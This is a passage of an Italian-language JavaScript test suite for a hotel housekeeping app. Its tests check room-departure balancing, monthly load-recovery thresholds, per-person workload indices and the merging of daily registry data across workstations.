  ok('scarto: Matarese con 2 giorni conta (13/12/2026)', _hkMeseScarto([L('AM',30,2),L('LC',10,2)]), 20);
  ok('scarto: Matarese a zero giorni → 0',           _hkMeseScarto([L('AM',0,0),L('LC',10,2)]), 0);
  ok('scarto: senza Matarese → 0',                   _hkMeseScarto([L('LC',10,3)]), 0);
  ok('il motore parte dallo scarto del mese',        / G0=GF\+GP;/.test(String(hkSuggestMoves))&&/ GP=_hkMeseGap\(\);/.test(String(hkSuggestMoves)), true);
  ok('spareggio sul carico, non sulle partenze',     / _scMese=GF\+GP;/.test(String(hkSuggestMoves))&&/x\.dC/.test(String(hkSuggestMoves))&&!/_hkMeseTotali\(\);return t\.M-t\.A/.test(String(hkSuggestMoves)), true);
  ok('senza mosse: riga del mese con i già fatti',    /Altre \+2,2<\/strong> \(di cui già fatti: Matarese \+1,8\) — nessuna mossa possibile/.test(_hkCaricoRiga({gap:-2.2,mese:1.8})), true);
  ok('senza mosse: mese in pari',                    /in pari<\/strong> — nessuna mossa necessaria/.test(_hkCaricoRiga({gap:0.1,mese:0})), true);
  ok('senza mosse la riga si vede',                  /else if\(c\.ok&&c\.caricoSett\)\{/.test(String(renderHkSuggestions))&&/_hkCaricoRiga\(c\.caricoSett\)/.test(String(renderHkSuggestions)), true);
  ok('il mese passato si ferma a ieri',              /ieri\.setDate\(o\.getDate\(\)-1\)/.test(String(_hkMeseGap)), true);
})();
sez('Bilanciamento Camere: registro del 10/11 corretto dal PMS (13/12/2026)');
(function () {
  var _pp = pianoData;
  try {
    pianoData = { stampato: '09/11/2026', giorni: [{ data: '09/11/2026' }, { data: '10/11/2026' }] };
    ok('Piano di oggi non caricato: avviso', /Il Piano di oggi non è ancora caricato<\/strong> \(l'ultimo è del 9\/11\)/.test(_hkPianoOggiHtml(new Date(2026, 10, 10, 9))), true);
    ok('Piano di oggi caricato: nessun avviso', _hkPianoOggiHtml(new Date(2026, 10, 9, 9)), '');
    ok('avviso in cima al Bilanciamento', /_hkPianoOggiHtml\(\)\+avviso/.test(String(_renderRoomDivision)), true);
  } finally { pianoData = _pp; }
  var g = _hkStoricoGiorno(HK_MESE_STORICO['2026-11-10']);
  ok('10/11: Art 1 e Art 14 in partenza', g.P.indexOf('Art 1') >= 0 && g.P.indexOf('Art 14') >= 0, true);
  ok('10/11: Art 4 e Art 22 in fermata', g.F.indexOf('Art 4') >= 0 && g.F.indexOf('Art 22') >= 0, true);
  ok('10/11: partenze Matarese · Altre', g.m + '·' + g.a, '1·2');
})();

sez('Bilanciamento Camere: una postazione ferma a un Piano vecchio non riscrive i giorni buoni (20/12/2026)');
// QM: «il Piano viene caricato tutti i giorni»: il 14/12 era giusto fino al 18/12, poi una postazione
// ferma all'8/12 l'ha riscritto con la previsione. Camere vere, nessun ospite.
(function () {
  var h = _hkMese()['2026-12-14'];
  ok('14/12: Art 2, 4, 12 e Liborio in partenza', ['Art 2', 'Art 4', 'Art 12', 'Liborio'].every(function (c) { return h.P.indexOf(c) >= 0; }), true);
  ok('14/12: Art 17 in fermata', h.F.indexOf('Art 17') >= 0, true);
  ok('14/12: la Boutique resta', (h.B || []).length + '·' + (h.BF || []).length, '5·3');
  var n29 = _hkMese()['2026-11-29'], n30 = _hkMese()['2026-11-30'];
  ok('29/11: Art 5 e Art 15 in partenza', n29.P.indexOf('Art 5') >= 0 && n29.P.indexOf('Art 15') >= 0, true);
  ok('30/11: Art 6 in fermata, Boutique dal backup', n30.F.indexOf('Art 6') >= 0 && (n30.B || []).length > 0, true);
  var buono = { m: 4, a: 4, P: ['Art 2'], F: ['Art 17'], s: '2026-12-14' };
  var vecchio = { m: 3, a: 3, P: ['Art 3'], F: ['Art 1'], s: '2026-12-08' };
  var senzaS = { m: 4, a: 1, P: ['Art 12'], F: ['Art 1'] };
  // la postazione ferma: base senza quei giorni, locale con la previsione, cloud col giorno buono
  var base = { '2026-12-08': { m: 1 } };
  var loc = { '2026-12-08': { m: 1 }, '2026-12-14': vecchio, '2026-12-10': vecchio };
  var cloud = { '2026-12-08': { m: 1 }, '2026-12-14': buono, '2026-12-10': senzaS };
  var f = _hkMeseFondi(_qmTre(base, loc, cloud), loc, cloud);
  ok('Piano del giorno batte la previsione di una postazione ferma', f['2026-12-14'].s, '2026-12-14');
  ok('registro senza data di stampa batte la previsione', JSON.stringify(f['2026-12-10']), JSON.stringify(senzaS));
  var f2 = _hkMeseFondi(_qmTre(base, cloud, loc), cloud, loc);
  ok('vale anche al contrario (locale buono, cloud vecchio)', f2['2026-12-14'].s, '2026-12-14');
  var prev2 = { m: 1, P: [], F: [], s: '2026-12-12' };
  ok('fra due previsioni vince la più recente', _hkMeseFondi({ '2026-12-14': vecchio }, { '2026-12-14': vecchio }, { '2026-12-14': prev2 })['2026-12-14'].s, '2026-12-12');
  // Seconda difesa: una postazione ferma non scrive proprio (Piano dell'8/12 aperto il 18/12).
  var pz = function (stamp, giorno, camera) { return { stampato: stamp, giorni: [{ data: giorno, soulart: { partenze: [camera], fermate: [], cambi: [], arrivi: [] } }] }; };
  var sal = localStorage.getItem(HK_MESE_KEY), _sal = _qmElencoSalva, _sto3 = HK_MESE_STORICO;
  _qmElencoSalva = function () { return Promise.resolve(true); }; HK_MESE_STORICO = {};
  try {
    localStorage.setItem(HK_MESE_KEY, '{}');
    ok('Piano dell\'8/12 aperto il 18/12: non scrive', _hkMeseRegistra(pz('08/12/2031', '14/12/2031', 'Art 3'), new Date(2031, 11, 18, 12)) + ' ' + Object.keys(_hkMeseGrezzo()).length, 'false 0');
    ok('Piano di ieri: scrive', _hkMeseRegistra(pz('17/12/2031', '17/12/2031', 'Art 2'), new Date(2031, 11, 18, 12)), true);
    localStorage.setItem(HK_MESE_KEY, JSON.stringify({ '2031-12-18': { m: 1, a: 0, P: ['Art 2'], F: [], s: '2031-12-18' } }));
    ok('Piano più vecchio dell\'ultimo registrato: non scrive', _hkMeseRegistra(pz('17/12/2031', '17/12/2031', 'Art 9'), new Date(2031, 11, 18, 12)) + ' ' + !_hkMeseGrezzo()['2031-12-17'], 'false true');
  } finally {
    _qmElencoSalva = _sal; HK_MESE_STORICO = _sto3;
    if (sal === null) localStorage.removeItem(HK_MESE_KEY); else localStorage.setItem(HK_MESE_KEY, sal);
  }
  ok('la fusione del registro passa da _hkMeseFondi', /HK_MESE_KEY\)fuso=_hkMeseFondi/.test(String(_qmElencoAssorbi)), true);
})();

sez('Bilanciamento Camere: recupero del mese oltre il 10%, fino a rientrare sotto il 5% (13/12/2026)');
// QM: «questo mese Matarese ha 66 partenze contro 44 e un carico 19,1 contro 12,0 … quando il carico si
// sbilancia eccessivamente bisogna intervenire con un bilanciamento differente». Nomi e camere inventati.
(function () {
  var L = function (sigla, idx, gg) { return { sigla: sigla, car: idx * gg, gg: gg, idx: idx }; };
  var r = _hkRecuperoCalc([L('AM', 19.1, 11), L('XA', 11.1, 7), L('XB', 13.7, 3), L('XC', 13.3, 1)]);
  ok('19,1 contro 12,0: recupero acceso verso le Altre', r.attivo + '|' + r.verso, 'true|altre');
  ok('scarto in percentuale (+59%)', _hkPerc(r.perc), '+59%');
  ok('caso limite: servono tutti i giorni della settimana', r.giorni >= 7, true);
  ok('soglie: si accende al 10%, rientra al 5%', HK_RECUPERO_SOGLIA + ' ' + HK_RECUPERO_RIENTRO, '0.1 0.05');
  ok('sotto il 10% non si accende (+8%)', _hkRecuperoCalc([L('AM', 12.96, 10), L('XA', 12, 10)]).attivo, false);
  ok('sopra il 10% si accende (+12%)', _hkRecuperoCalc([L('AM', 13.44, 10), L('XA', 12, 10)]).attivo, true);
  ok('gia\' acceso: a +8% resta acceso', _hkRecuperoCalc([L('AM', 12.96, 10), L('XA', 12, 10)], true).attivo, true);
  ok('gia\' acceso: a +4% si spegne', _hkRecuperoCalc([L('AM', 12.48, 10), L('XA', 12, 10)], true).attivo, false);
  ok('i giorni contano fino al 5%: a +8% con 10+10 giorni ne serve 1', _hkRecuperoCalc([L('AM', 12.96, 10), L('XA', 12, 10)], true).giorni, 1);
  ok('la traccia passa lo stato del giorno prima', /_hkRecuperoCalc\(_hkIndicePersone\(p1,ieri,datiDi\),prima\)/.test(String(_hkRecuperoStorico)) && /_hkRecuperoStorico\(ym0,o\.getDate\(\)\)/.test(String(_hkRecupero)), true);
  ok('anche al contrario: verso Matarese', _hkRecuperoCalc([L('AM', 10, 10), L('XA', 13, 10)]).verso, 'matarese');
  ok('senza Matarese: spento', _hkRecuperoCalc([L('XA', 13, 10)]).attivo, false);
  // Almeno 7 giorni lavorati (QM, 13/12/2026: a novembre si accendeva il 4 a +35% con 2 giorni).
  ok('meno di 7 giorni: non si accende nemmeno a +35%', _hkRecuperoCalc([L('AM', 9, 2), L('XA', 6.67, 2)]).attivo + '|' + _hkRecuperoCalc([L('AM', 9, 2), L('XA', 6.67, 2)]).pochi, 'false|true');
  ok('Altre con meno di 7 giorni: non si accende', _hkRecuperoCalc([L('AM', 15, 10), L('XA', 10, 6)]).attivo, false);
  ok('7 giorni a testa: si accende', _hkRecuperoCalc([L('AM', 15, 7), L('XA', 10, 7)]).attivo, true);
  // Giorni scelti: da domani, solo del mese del recupero, al massimo quanti ne servono.
  var GG = [{ data: '28/12/2026' }, { data: '29/12/2026' }, { data: '30/12/2026' }, { data: '31/12/2026' }, { data: '01/01/2027' }];
  ok('obiettivo: da domani, quanti servono', _hkObiettivoDa({ attivo: true, verso: 'altre', giorni: 2, ym: '2026-12' }, GG, 1).join(','), '0,-2.5,-2.5,0,0');
  ok('obiettivo: mai nel mese dopo', _hkObiettivoDa({ attivo: true, verso: 'matarese', giorni: 9, ym: '2026-12' }, GG, 1).join(','), '0,2.5,2.5,2.5,0');
  // Nei giorni di recupero (19/12/2026: 2 camere in più alle Altre): pari, Matarese +1 e Altre +1 sono
  // da sistemare; Altre +2 e +3 vanno bene; +4 troppo.
  var _ob = _hkObiettivo;
  _hkObiettivo = _hkObiettivoDa({ attivo: true, verso: 'altre', giorni: 1 }, [{}], 0);
  ok('recupero: 2 camere in più alle Altre', [_hkSbil(2, 2, 0), _hkSbil(3, 2, 0), _hkSbil(2, 3, 0), _hkSbil(2, 4, 0), _hkSbil(1, 4, 0), _hkSbil(1, 5, 0)].join(','), 'true,true,true,false,false,true');
  _hkObiettivo = _ob;
  // 19/12/2026: il 19 dicembre restano 12 giorni nel mese; «servono 25 giorni» non si dice più.
  var _g19 = new Date(2026, 11, 19, 12);
  ok('giorni del recupero: mai più di quelli che restano nel mese', _hkRecGiorni({ giorni: 25 }, _g19).n + '|' + _hkRecGiorni({ giorni: 5 }, _g19).n, '12|5');
  ok('giorni del recupero: lo dice in parole', /restano 12 giorni e ne servirebbero 25: 2 camere in partenza in più alle Altre in tutti i giorni fino a fine mese, che recuperano circa il 48%/.test(_hkRecGiorniTesto({ giorni: 25, verso: 'altre' }, _g19)), true);
  // Il motore: G3 a 2 · 2 (pari). Senza recupero niente; col recupero una partenza va alle Altre.
  var _piano = pianoData, _oggi = pianoGetGiornoIdx, _rec = _hkRecupero;
  var base = new Date(); base.setHours(12, 0, 0, 0);
  var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
    var d = new Date(base); d.setDate(base.getDate() + i);
    return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
             soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] }, boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
  });
  ['Art 4', 'Art 5', 'Art 14', 'Art 15'].forEach(function (r) { G[2].soulart.arrivi.push(r); G[3].soulart.partenze.push(r); });
  var tipi = {}; ['Art 4', 'Art 5', 'Art 14', 'Art 15', 'Art 16'].forEach(function (r) { tipi[r] = 'AS SUP'; });
  pianoData = { stampato: G[0].data, giorni: G, incArr: [], incPar: [], tipi: tipi };
  pianoGetGiornoIdx = function () { return 0; };
  var ym3 = _hkIso(G[3].data).slice(0, 7);
  try {
    _hkRecupero = function () { return _hkRecuperoCalc([]); };
    var a = hkSuggestMoves(3, 3);
    ok('senza recupero: G3 2 · 2 è in pari, nessuna mossa', a.focus.sbilanciato + '|' + a.mosse.length, 'false|0');
    _hkRecupero = function () { return { attivo: true, verso: 'altre', giorni: 7, ym: ym3, idxM: 19.1, idxA: 12, perc: 0.59, gM: 11, gA: 11 }; };
    var b = hkSuggestMoves(3, 3);
    ok('col recupero: G3 è da sistemare', b.focus.sbilanciato, true);
    var m = b.mosse[0] || {};
    ok('col recupero: una partenza da Matarese alle Altre', b.mosse.length > 0 && MATARESE.has(m.from) && !MATARESE.has(m.to), true);
    ok('il motore dice che c\'è il recupero', !!(b.recupero && b.recupero.attivo), true);
    ok('le schedine e la fascia lo dicono', /_recRiga/.test(String(renderHkSuggestions)) && /recupero del mese: \$\{HK_RECUPERO_CAMERE\} camere in più/.test(String(renderHkSuggestions)) && /_hkRecuperoFascia\(\)\+avviso/.test(String(_renderRoomDivision)), true);
  } finally { pianoData = _piano; pianoGetGiornoIdx = _oggi; _hkRecupero = _rec; _hkObiettivo = null; }
  ok('riga sotto il Totale mese', /_hkRecuperoRiga\(ymSel,fineSel\.getDate\(\),!_hkMeseSel\)/.test(String(renderHkWeekViewContainer)), true);
  // Traccia: testo leggibile giorno per giorno.
  var t = _hkRecuperoTesto([{ g: 9, rec: r, pM: 6, pA: 4, lavorato: true }, { g: 1, rec: _hkRecuperoCalc([]), pM: 0, pA: 0, lavorato: false }], '2026-12');
  ok('traccia: tabella con giorno, indici, scarto, recupero, partenze', /9 dic<\/td><td class="r">19,1 · 12,0<\/td>/.test(t) && /\+59%/.test(t) && /→ Altre · \d+ gg/.test(t) && /6 · 4<\/td>/.test(t), true);
  ok('traccia: riassunto dei giorni di recupero', /Recupero acceso <strong>1 giorno<\/strong> verso le Altre \(9 dic\)/.test(t) && /Matarese <strong>6<\/strong> · Altre <strong>4<\/strong>/.test(t), true);
  ok('traccia: giorno senza dati con il trattino', /1 dic<\/td><td class="r">—<\/td>/.test(t) && !/\n/.test(t), true);
})();

sez('Bilanciamento Camere: con le partenze dispari si bilancia il carico della settimana (29/11/2026)');
// QM: «quando le camere in partenza sono dispari c'è per forza uno sbilanciamento: approfittane per
// proporre comunque dei cambi che bilancino meglio il carico settimanale». Camere inventate.
(function () {
  var _piano = pianoData, _oggi = pianoGetGiornoIdx;
  var base = new Date(); base.setHours(12, 0, 0, 0);
  var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
    var d = new Date(base); d.setDate(base.getDate() + i);
    return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
             soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] }, boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
  });
  // G3: Matarese 1 (Art 5) contro Altre 2 (Art 14, 15): dispari, in pari. Art 4 di Matarese libera.
  ['Art 5', 'Art 14', 'Art 15'].forEach(function (r) { G[2].soulart.arrivi.push(r); G[3].soulart.partenze.push(r); });
  // Carico in più alle Altre: Art 16 in casa da G1 a G5 (fermate).
  G[1].soulart.arrivi.push('Art 16'); [2, 3, 4].forEach(function (i) { G[i].soulart.fermate.push('Art 16'); }); G[5].soulart.partenze.push('Art 16');
  var tipi = {}; ['Art 4', 'Art 5', 'Art 14', 'Art 15', 'Art 16'].forEach(function (r) { tipi[r] = 'AS SUP'; });
  pianoData = { stampato: G[0].data, giorni: G, incArr: [], incPar: [], tipi: tipi };
  pianoGetGiornoIdx = function () { return 0; };
  try {
    var n = hkSuggestMoves(3);
    ok('le partenze sono in pari ovunque: nessuna mossa normale', n.sbilanciati.length + '|' + n.mosse.length, '0|0');
    var c = hkSuggestMoves(3, null, 'carico');
    ok('il carico della settimana pende verso le Altre', c.caricoSett.gap < -1, true);
    ok('propone una mossa per il carico', c.mosse.length > 0, true);
    var m = c.mosse[0] || { giorni: {}, settimana: { da: 0, a: 0 } };
    ok('che porta la partenza in più a Matarese (Art 4)', m.to === 'Art 4' && !MATARESE.has(m.from), true);
    ok('nessun giorno diventa sbilanciato', Object.keys(m.giorni).every(function (d) { var g = m.giorni[d]; return !_hkSbil(g.aQ[0], g.aQ[1]); }), true);
    ok('e il carico della settimana si avvicina', Math.abs(m.settimana.a) < Math.abs(m.settimana.da), true);
    ok('in parole', _hkChiCarico(-6.5) + '|' + _hkChiCarico(2) + '|' + _hkChiCarico(0.1), 'Altre +6,5|Matarese +2|in pari');
    // QM: «il carico di martedì è passato da 5,5/6 a 7,5/4, non va bene». Nessuna mossa può lasciare
    // un giorno con il carico più storto di prima, oltre 2. Art 16 → Art 4 (il soggiorno con le
    // fermate) cambia ogni giorno di 1 per parte: da pari arriva a 2, ammesso.
    ok('nessun giorno finisce col carico più storto (oltre 2)', c.mosse.every(function (x) {
      return Object.keys(x.giorni).every(function (d) { var g = x.giorni[d];
        return Math.abs(g.aC[0] - g.aC[1]) <= Math.max(Math.abs(g.daC[0] - g.daC[1]), 2) + 1e-9; }); }), true);
  } finally { pianoData = _piano; pianoGetGiornoIdx = _oggi; }
})();

// ---------------------------------------------------------------------------
sez('Bilanciamento Camere: bilanciare la settimana non rovina il carico di un giorno pari (29/11/2026)');
// QM: «così il carico di martedì è passato da 5,5/6 a 7,5/4, non va bene». Caso ricostruito: G3 ha
// le partenze dispari (1 · 2) ma il carico già pari (4 · 4, Matarese ha anche due fermate). Invertire
// la partenza (Art 14 → Art 4) aiuterebbe la settimana ma porterebbe G3 a 6 · 2: non si propone.
(function () {
  var _piano = pianoData, _oggi = pianoGetGiornoIdx;
  var base = new Date(); base.setHours(12, 0, 0, 0);
  var G = [0, 1, 2, 3, 4, 5, 6].map(function (i) {
    var d = new Date(base); d.setDate(base.getDate() + i);
    return { label: 'G' + i, data: String(d.getDate()).padStart(2, '0') + '/' + String(d.getMonth() + 1).padStart(2, '0') + '/' + d.getFullYear(),
             soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] }, boutique: { partenze: [], fermate: [], cambi: [], arrivi: [] },
             liborio: { partenze: [], fermate: [], cambi: [], arrivi: [] } };
  });
  ['Art 5', 'Art 14', 'Art 15'].forEach(function (r) { G[2].soulart.arrivi.push(r); G[3].soulart.partenze.push(r); });
  ['Art 6', 'Art 7'].forEach(function (r) { G[1].soulart.arrivi.push(r); G[2].soulart.fermate.push(r); G[3].soulart.fermate.push(r); G[4].soulart.partenze.push(r); });
  // La settimana pende verso le Altre: Art 16–19 in casa da G4 a G6 (fermate G5, partenze G6).
  ['Art 16', 'Art 17', 'Art 18', 'Art 19'].forEach(function (r) { G[4].soulart.arrivi.push(r); G[5].soulart.fermate.push(r); G[6].soulart.partenze.push(r); });
  var tipi = {}; ['Art 4', 'Art 5', 'Art 6', 'Art 7', 'Art 14', 'Art 15', 'Art 16', 'Art 17', 'Art 18', 'Art 19'].forEach(function (r) { tipi[r] = 'AS SUP'; });
  pianoData = { stampato: G[0].data, giorni: G, incArr: [], incPar: [], tipi: tipi };
  pianoGetGiornoIdx = function () { return 0; };
  try {
    var c = hkSuggestMoves(10, null, 'carico');
    ok('il caso di prova: G3 ha partenze 1 · 2 e carico pari', c.giorni[3].pM + '·' + c.giorni[3].pA + ' ' + c.giorni[3].cM + '·' + c.giorni[3].cA, '1·2 4·4');
    ok('la settimana pende verso le Altre', c.caricoSett.gap < -1, true);
    ok('non propone di portare la partenza di G3 a Matarese (G3 diventerebbe 6 · 2)',
       c.mosse.some(function (x) { var g = x.giorni[3]; return g && Math.abs(g.aC[0] - g.aC[1]) > 2; }), false);
  } finally { pianoData = _piano; pianoGetGiornoIdx = _oggi; }
})();

// ---------------------------------------------------------------------------
sez('Bilanciamento Camere: indice di carico per persona (29/11/2026)');
// QM: «mi interessano le persone, non i gruppi di camere» e «il carico fino a quel giorno, non in
// previsione». Carico medio dei giorni lavorati, dalle sigle dell'Operativa HKP; ND, RP, NE e LIB non
// contano. Camere e sigle inventate (le sigle sono quelle delle schede: AM, LC, RO).
(function () {
  var prima = null; try { prima = localStorage.getItem(HK_MESE_KEY); } catch (e) {}
  var _sto = HK_MESE_STORICO, _cur = hkpNCurMon;
  try {
    HK_MESE_STORICO = {};
    ok('righe dell\'Operativa', _hkRigaHkp('Art 5') + ' ' + _hkRigaHkp('Art 14') + ' ' + _hkRigaHkp('Liborio') + ' ' + _hkRigaHkp('Art 22'), '4 14 32 10');
    // Registro: G1 partenze Art 5, Art 14; fermate Art 4, Art 15, San Liborio. G2 partenza Art 1 (2,5), fermata Art 20.
    // G3 c'è solo il vecchio conteggio, senza le camere.
    localStorage.setItem(HK_MESE_KEY, JSON.stringify({
      '2031-05-01': { m: 1, a: 1, P: ['Art 5', 'Art 14'], F: ['Art 4', 'Art 15', 'Liborio'] },
      '2031-05-02': { m: 1, a: 0, P: ['Art 1'], F: ['Art 20'] },
      '2031-05-03': { m: 2, a: 2 },
      '2031-05-04': { m: 0, a: 1, P: ['Art 15'], F: [] } }));
    // Operativa: AM fa Art 5 e Art 14 (della altre: si spostano) il G1 e Art 1 il G2; LC e RO dividono
    // Art 15 il G1; Art 4 è RP, San Liborio LIB, Art 20 ND. Il G3 AM sigla Art 5 (giorno senza camere
    // nel registro); il G4 LC sigla Art 15, ma il G4 è dopo «oggi».
    var dati = { 'camere:4_1': 'AM', 'camere:14_1': 'AM', 'camere:15_1': 'LC/RO', 'camere:3_1': 'RP', 'camere:32_1': 'LIB',
                 'camere:0_2': 'AM', 'camere:20_2': 'ND', 'camere:4_3': 'AM', 'camere:15_4': 'LC' };
    var L = _hkIndicePersone(new Date(2031, 4, 1, 12), new Date(2031, 4, 3, 12), function () { return dati; });
    var di = function (sg) { var x = L.filter(function (y) { return y.sigla === sg; })[0]; return x ? _hkIdxFmt(x.idx) + ' su ' + x.gg : '—'; };
    // AM: G1 2 + 2, G2 2,5 → 6,5 / 2 giorni (il G3 non si sa quanto pesa: non entra).
    ok('per persona: anche le camere dell\'altra, diviso per i suoi giorni', di('AM'), '3,3 su 2');
    ok('due sigle sulla stessa camera: il peso si divide', di('LC') + ' · ' + di('RO'), '0,5 su 1 · 0,5 su 1');
    ok('ND, RP, NE e LIB non sono persone', L.map(function (x) { return x.sigla; }).sort().join(), 'AM,LC,RO');
    ok('solo fino a oggi: il giorno dopo non entra', di('LC'), '0,5 su 1');
    ok('il nome dalla sigla', L[0].nome, 'Matarese');
    var pf = function (sg) { var x = L.filter(function (y) { return y.sigla === sg; })[0]; return x.part + '/' + x.ferm; };
    // AM: partenze Art 5, Art 14, Art 1 = 3, nessuna fermata; LC: mezza fermata (Art 15 con RO).
    ok('partenze e fermate fatte da ciascuna', pf('AM') + ' · ' + pf('LC'), '3/0 · 0/0.5');
    var tab = _hkPersoneTabella(L, '');
    ok('nella tabella: mezza camera con la virgola', /0,5/.test(tab) && />Matarese</.test(tab), true);
    // Dal 13/12/2026 l'indice si mostra anche con 1 giorno lavorato (gli extra di passaggio, es. ANT).
    var tre = _hkPersoneTabella([{ sigla: 'RO', nome: 'Roberta', gg: 1, idx: 21.5, part: 9, ferm: 2 }, { sigla: 'AM', nome: 'Matarese', gg: 3, idx: 15.2, part: 31, ferm: 20 }], '');
    ok('indice anche con 1 giorno lavorato', HK_IDX_MIN_GG + ' ' + /21,5/.test(tre) + ' ' + /15,2/.test(tre) + ' ' + />9</.test(tre), '1 true true true');
    // Un giorno passato si registra una volta (09/12/2026): un Piano caricato dopo non lo riscrive.
    (function () {
      var salvato = localStorage.getItem(HK_MESE_KEY);
      var pi = function (stamp, camera) { return { stampato: stamp, giorni: [{ data: '10/02/2032', soulart: { partenze: [camera], fermate: [], cambi: [], arrivi: [] } }] }; };
      // oggi = il 10/02: dal 20/12/2026 scrive solo un Piano stampato oggi o ieri.
      var oggi = new Date(2032, 1, 10, 12), P = function () { var r = _hkMeseGrezzo()['2032-02-10']; return r ? r.P.join() : '-'; };
      try {
        localStorage.setItem(HK_MESE_KEY, '{}');
        _hkMeseRegistra(pi('09/02/2032', 'Art 1'), oggi);
        ok('registro: la prima volta si scrive (anche da una previsione)', P(), 'Art 1');
        _hkMeseRegistra(pi('10/02/2032', 'Art 2'), oggi);
        ok('registro: il Piano stampato quel giorno lo corregge', P(), 'Art 2');
        _hkMeseRegistra(pi('09/02/2032', 'Art 3'), oggi);
        _hkMeseRegistra(pi('11/02/2032', 'Art 4'), oggi);
        ok('registro: un Piano caricato dopo, o più vecchio, non lo riscrive', P(), 'Art 2');
        // 13/12/2026 (10/11 senza il suo Piano): la previsione ricorda da quale Piano viene, si migliora
        // con un Piano stampato più tardi e l'avviso la nomina.
        localStorage.setItem(HK_MESE_KEY, '{}');
        _hkMeseRegistra(pi('09/02/2032', 'Art 5'), oggi);
        ok('previsione: ricorda il Piano da cui viene', _hkMeseGrezzo()['2032-02-10'].s, '2032-02-09');
        _hkMeseRegistra(pi('08/02/2032', 'Art 6'), oggi);
        ok('previsione: uno più vecchio no', P(), 'Art 5');
        var LP = _hkIndicePersone(new Date(2032, 1, 10, 12), new Date(2032, 1, 10, 12), function () { return { 'camere:4_10': 'LC' }; });
        ok('previsione: segnalata nel conto', JSON.stringify(LP.previsti) + ' ' + /Giorno contato da una previsione: 10/.test(_hkAvvisoConto(LP)) + ' ' + /10 · dal Piano del 9 feb/.test(_hkAvvisoTesto(LP)), '[{"gn":10,"s":"2032-02-09"}] true true');
        _hkMeseRegistra(pi('10/02/2032', 'Art 2'), oggi);
        ok('previsione: il Piano del giorno la sostituisce e non è più previsione', P() + ' ' + _hkIndicePersone(new Date(2032, 1, 10, 12), new Date(2032, 1, 10, 12), function () { return { 'camere:4_10': 'LC' }; }).previsti.length, 'Art 2 0');
      } finally { if (salvato === null) localStorage.removeItem(HK_MESE_KEY); else localStorage.setItem(HK_MESE_KEY, salvato); }
    })();
    ok('dicembre 1-5 rimesso a posto: Art 20 l\'1, Art 11 il 2 e il 3, Art 1 il 5', (function () { var t = leggi('app.js'), r = function (d) { var m = t.match(new RegExp("'2026-12-0" + d + "':\\{m:\\d+,a:\\d+,P:'([^']*)',F:'([^']*)'")); return m ? { P: m[1].split(' '), F: m[2].split(' ') } : { P: [], F: [] }; }; return [r(1).P.indexOf('20') >= 0, r(2).F.indexOf('11') >= 0, r(3).F.indexOf('11') >= 0, r(5).P.indexOf('1') >= 0].join(); })(), 'true,true,true,true');
    // Avviso su cosa non entra nel conto (09/12/2026): giorno con sigle ma senza registro = non contato, e lo dice.
    var L20 = _hkIndicePersone(new Date(2031, 4, 19, 12), new Date(2031, 4, 21, 12), function () { return { 'camere:15_20': 'LC', 'camere:0_21': 'ND' }; });
    ok('giorno con sigle e senza registro: segnalato', JSON.stringify(L20.saltati), '[20]');
    ok('giorno con solo ND/RP o vuoto: nessun avviso', _hkIndicePersone(new Date(2031, 4, 21, 12), new Date(2031, 4, 21, 12), function () { return { 'camere:0_21': 'ND' }; }).saltati.length, 0);
    ok('l\'avviso sta sotto la tabella a due righe', /Giorno non contato: 20/.test(_hkGruppiTabella(L20.concat([{ sigla: 'AM', nome: 'Matarese', gg: 1, idx: 1, car: 1, part: 1, ferm: 0 }]).slice(0), '')) === false && /Giorno non contato: 20/.test(_hkAvvisoConto(L20)) && /1 camera con sigla non conta/.test(_hkAvvisoConto({ saltati: [], senzaTipo: 1 })) && _hkAvvisoConto({ saltati: [], senzaTipo: 0 }) === '', true);
    ok('l\'avviso dice quali camere e quando', (function () { var x = [{ sigla: 'AM' }]; x.saltati = [4]; x.senzaTipo = 1; x.dett = [{ iso: '2026-12-05', cam: 'Art 2', chi: ['AM'] }, { iso: '2026-12-02', cam: 'Art 12', chi: ['AM', 'LC'] }]; var t = _hkAvvisoTesto(x); return /2 dic · Art 12 · Matarese \+ Cavaliere\n5 dic · Art 2 · Matarese/.test(t) && /senza registro[^\n]*: 4/.test(t) && /hkAvvisoDettaglio\(\d+\)/.test(_hkAvvisoConto(x)); })(), true);
    ok('la tabella mostra l\'avviso', (function () { var x = [{ sigla: 'AM', nome: 'Matarese', gg: 3, idx: 1, car: 3, part: 1, ferm: 0 }]; x.saltati = [4, 5]; x.senzaTipo = 0; return /Giorni non contati: 4, 5/.test(_hkGruppiTabella(x, '')); })(), true);
    // Matarese e Altre su due righe (09/12/2026): le altre sommate, sotto una per una.
    var gr = _hkGruppiTabella([{ sigla: 'AM', nome: 'Matarese', gg: 7, idx: 18.9, car: 132, part: 40, ferm: 41 }, { sigla: 'AN', nome: 'Anushka', gg: 4, idx: 13, car: 52, part: 17, ferm: 14 }, { sigla: 'CA', nome: 'Cavaliere', gg: 3, idx: 10.2, car: 30.6, part: 11, ferm: 8 }], '');
    ok('Matarese / Altre: due righe e sotto le altre', (gr.match(/<tr/g) || []).length + ' ' + (gr.match(/hk5-sub/g) || []).length, '5 2');
    ok('Altre: partenze e fermate sommate, indice sul totale', />Altre</.test(gr) && /<td class="r">28<\/td><td class="r">22<\/td><td class="r hk5-idx"[^>]*>11,8</.test(gr), true);
    ok('Altre: sotto ciascuna col suo nome', />Anushka</.test(gr) && />Cavaliere</.test(gr), true);
    // Il Riepilogo Housekeepers usa lo stesso calcolo, sulle caselle della sua griglia (un mese passato).
    var reg = JSON.parse(localStorage.getItem(HK_MESE_KEY)), reg25 = {};
    Object.keys(reg).forEach(function (k) { reg25[k.replace('2031-05', '2025-05')] = reg[k]; });
    localStorage.setItem(HK_MESE_KEY, JSON.stringify(reg25));
    _hkpNdata['sa_2025-05'] = dati;
    hkpNCurMon = function () { return '2025-05'; };
